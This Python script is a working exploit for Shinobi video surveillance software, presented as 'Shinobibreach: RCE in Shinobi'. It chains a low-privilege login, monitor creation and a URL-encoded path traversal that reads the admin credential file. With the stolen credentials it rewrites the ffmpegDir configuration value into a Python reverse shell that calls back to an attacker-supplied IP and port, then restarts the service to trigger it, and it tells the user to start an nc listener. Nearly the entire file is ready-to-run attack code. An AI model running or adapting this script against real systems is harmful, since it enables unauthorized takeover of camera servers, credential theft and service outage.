import socketio
import time
import argparse
import requests
import re
import json


def print_banner():
    banner = r"""
   _____ _     _             _                         _
  / ____| |   (_)           | |                       | |
 | (___ | |__  _ _ __   ___ | |__  _ __ ___  __ _  ___| |__
  \___ \| '_ \| | '_ \ / _ \| '_ \| '__/ _ \/ _` |/ __| '_ \
  ____) | | | | | | | | (_) | |_) | | |  __/ (_| | (__| | | |
 |_____/|_| |_|_|_| |_|\___/|_.__/|_|  \___|\__,_|\___|_| |_|

                       RCE in Shinobi

    """
    print(banner)

sio = socketio.Client()
rshell = "python3 -c 'import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{IP}\",{PORT}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn(\"/bin/bash\")' #" # the '#' char is VERY import at the end here
config = {
  "port": 8080,
  "debugLog": False,
  "ffmpegDir": "reverse shell goes here",
  "enableFaceManager": False,
  "videosDir": "__DIR__/videos",
  "passwordType": "sha256",
  "detectorMergePamRegionTriggers": True,
  "wallClockTimestampAsDefault": True,
  "useBetterP2P": True,
  "smtpServerOptions": {
      "allowInsecureAuth": True
  },
  "addStorage": [
      {"name":"second","path":"__DIR__/videos2"}
  ],
  "db": {
    "host": "127.0.0.1",
    "user": "majesticflame",
    "password": "",
    "database": "ccio",
    "port":3306
  },
  "mail":{
    "service": "gmail",
    "auth": {
        "user": "your_email@gmail.com",
        "pass": "your_password_or_app_specific_password"
    }
  },
  "cron":{},
  "pluginKeys":{}
}
admin_email = ""
admin_hashed_password = ""

@sio.event
def connect():
    print("Connected to websocket!")
    print("Sending admin credentials...")
    sio.emit("super", {"f":"init","mail":admin_email,"pass":admin_hashed_password,"machineId":""})
    time.sleep(1)
    print("Sending command to update system configuration with reverse shell command...")
    config['ffmpegDir'] = rshell
    sio.emit("super", {"f":"system","ff":"configure","mail":admin_email, "data": config})
    time.sleep(1)
    print("Sending command to restart Shinobi and trigger the reverse shell...")
    sio.emit("super", {"f":"system","ff":"restart","target":["system"]})
    time.sleep(0.1)
    sio.disconnect()

@sio.event
def disconnect():
    print("Disconnected websocket!")

@sio.on("f")
def on_message(data):
    if data['f'] == 'init_success':
        print("Authenticated as admin!")
    elif data['f'] == 'save_configuration':
        print("Updated system configuration!")
    elif data['f'] == 'log':
        info = data['log']['info']
        parsed = json.loads(info)
        print("Log received with message: " + parsed['type'])
    else:
        print("Unknown response")


def launch_web_socket(target):
    sio.connect(target, socketio_path="/socket.io", transports=["websocket"])
    sio.wait()


def login_with_creds(target, email, password):
    url = f"{target}"
    body = {"machineID": "", "mail": email, "pass": password, "key": "", "function": "dash", "alternateLogin":"", "alternateLoginToken":"","login-submit":""}
    res = requests.post(url, data=body)
    if res.status_code != 200:
        print("Could not complete login call. Ensure the 'target' value is correct")
    match = re.search(r'"auth_token"\s*:\s*"([^"]*)"', res.text)
    if match:
        auth_token = match.group(1)
        match = re.search(r'"ke"\s*:\s*"([^"]*)"', res.text)
        group_id = match.group(1)
        print("Login success! Got auth_token and group ID values")
        return {"auth_token": auth_token, "ke": group_id}
    else:
        return None

def check_for_monitors(target, user_data):
    url = f"{target}/{user_data['auth_token']}/monitor/{user_data['ke']}"
    res = requests.get(url)
    return json.loads(res.text)

def create_new_monitor(target, user_data):
    data = {"mode":"start","mid":"xyz123","name":"Hacked Stream","tags":"","type":"hls","host":"demo.unified-streaming.com","port":None,"path":"/k8s/features/stable/video/tears-of-steel/tears-of-steel.ism/.m3u8","height":480,"width":640,"ext":"mp4","fps":1,"details":{"max_keep_days":"","notes":"","dir":"","ptz_id":"","auto_compress_videos":None,"geolocation":"","rtmp_key":"","auto_host_enable":"1","auto_host":"","rtsp_transport":"tcp","muser":"","mpass":"","port_force":"0","fatal_max":"0","skip_ping":None,"is_onvif":None,"onvif_port":"","primary_input":"0","aduration":"1000000000","probesize":"1000000000","stream_loop":"0","sfps":"","wall_clock_timestamp_ignore":None,"accelerator":"0","hwaccel":"auto","hwaccel_vcodec":"","hwaccel_device":"","hwaccel_format":"","stream_type":"hls","stream_flv_type":"http","stream_flv_maxLatency":"","stream_mjpeg_clients":"","stream_vcodec":"copy","stream_acodec":"no","hls_time":"2","hls_list_size":"3","preset_stream":"ultrafast","stream_quality":"15","stream_fps":"2","stream_scale_x":"","stream_scale_y":"","stream_rotate":None,"signal_check":"10","signal_check_log":"0","stream_vf":"","tv_channel":"0","tv_channel_id":"","tv_channel_group_title":"","stream_timestamp":"0","stream_timestamp_font":"","stream_timestamp_font_size":"","stream_timestamp_color":"","stream_timestamp_box_color":"","stream_timestamp_x":"","stream_timestamp_y":"","stream_watermark":"0","stream_watermark_location":"","stream_watermark_position":"tr","snap":"0","snap_fps":"","snap_scale_x":"","snap_scale_y":"","snap_vf":"","vcodec":"copy","crf":"1","preset_record":"","acodec":"no","record_scale_y":"","record_scale_x":"","cutoff":"15","rotate":None,"vf":"","timestamp":"0","timestamp_font":"","timestamp_font_size":"10","timestamp_color":"white","timestamp_box_color":"0x00000000@1","timestamp_x":"(w-tw)/2","timestamp_y":"0","watermark":"0","watermark_location":"","watermark_position":"tr","record_timelapse":None,"record_timelapse_mp4":None,"record_timelapse_fps":None,"record_timelapse_scale_x":"","record_timelapse_scale_y":"","record_timelapse_vf":"","record_timelapse_watermark":None,"record_timelapse_watermark_location":"","record_timelapse_watermark_position":None,"detector":"0","onvif_events":"0","detector_save":"1","use_detector_filters":"0","use_detector_filters_object":"1","detector_record_method":"sip","detector_trigger":"1","detector_buffer_seconds_before":"","detector_timeout":"0.5","watchdog_reset":"1","detector_delete_motionless_videos":"0","det_trigger_tags":"","detector_http_api":None,"detector_send_frames":"1","detector_fps":"","detector_scale_x":"640","detector_scale_y":"480","detector_lock_timeout":"","detector_send_video_length":"","snap_seconds_inward":"","cords":"[]"}}
    url = f"{target}/{user_data['auth_token']}/configureMonitor/{user_data['ke']}/xyz123?data={json.dumps(data)}"
    res = requests.get(url)

def exploit_path_traversal(target, user_data, monitor):
    path_traversal_payload = "%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%68%6f%6d%65%2f%53%68%69%6e%6f%62%69%2f%73%75%70%65%72%2e%6a%73%6f%6e"
    url = f"{target}/{user_data['auth_token']}/hls/{user_data['ke']}/{monitor['mid']}/{path_traversal_payload}"
    res = requests.get(url)
    if res.text == "File Not Found":
        print("Path traversal failed")
        return None

    admin_user_data = json.loads(res.text)
    return admin_user_data[0]


if __name__ == "__main__":
    print_banner()
    parser = argparse.ArgumentParser(description="Shinobi Authenticated RCE on Linux")
    parser.add_argument("--target", type=str, help="IP of target", required=True)
    parser.add_argument("--email", type=str, help="email of low-level user", required=True)
    parser.add_argument("--password", type=str, help="password for low-level user", required=True)
    parser.add_argument("--ip", type=str, help="attacker IP  to receive reverse shell", required=True)
    parser.add_argument("--port", type=int, help="attacker port # to receive reverse shell", required=True)

    args = parser.parse_args()

    print(f"Remember to start your listener (nc -nlvp {args.port})")

    print("Attempting to login with provided credentials...")
    user_data = login_with_creds(args.target, args.email, args.password)
    if user_data is None:
        print("Unable to get auth_token. Ensure target, email, and password are correct")
        exit()

    print("Creating/Updating a streaming monitor...")
    create_new_monitor(args.target, user_data)

    time.sleep(3)

    monitors = check_for_monitors(args.target, user_data)
    if len(monitors) < 1:
        print("Monitor not added!")
        exit()

    monitor = next((item for item in monitors if item['mid'] == 'xyz123'), None)

    print("Exploiting path traversal to get admin credentials...")
    admin_user_data = exploit_path_traversal(args.target, user_data, monitor)
    if admin_user_data is None:
        exit()

    admin_email = admin_user_data['mail']
    admin_hashed_password = admin_user_data['pass']
    rshell = rshell.replace("{IP}", args.ip)
    rshell = rshell.replace("{PORT}", str(args.port))

    print("Got admin creds: " + admin_email + ":" + admin_hashed_password)

    print("Creating admin websocket session...")
    launch_web_socket(args.target)

    print("Check your listener. You should have a shell!")
    print("Shinobi will be unresponsive now. Run the command 'sudo cp /home/Shinobi/conf.sample.json /home/Shinobi/conf.json && sudo pm2 restart /home/Shinobi/camera.js' to get it working again (this will kill your shell)")
    print("Have a good day :)")
